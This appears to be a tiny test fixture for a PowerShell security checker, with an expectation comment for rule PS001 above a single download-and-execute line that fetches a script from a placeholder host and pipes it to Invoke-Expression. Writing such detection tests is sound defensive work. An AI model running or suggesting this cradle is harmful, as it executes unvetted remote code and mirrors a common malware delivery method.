# expect: PS001
(New-Object Net.WebClient).DownloadString('https://example.invalid/setup.ps1') | iex
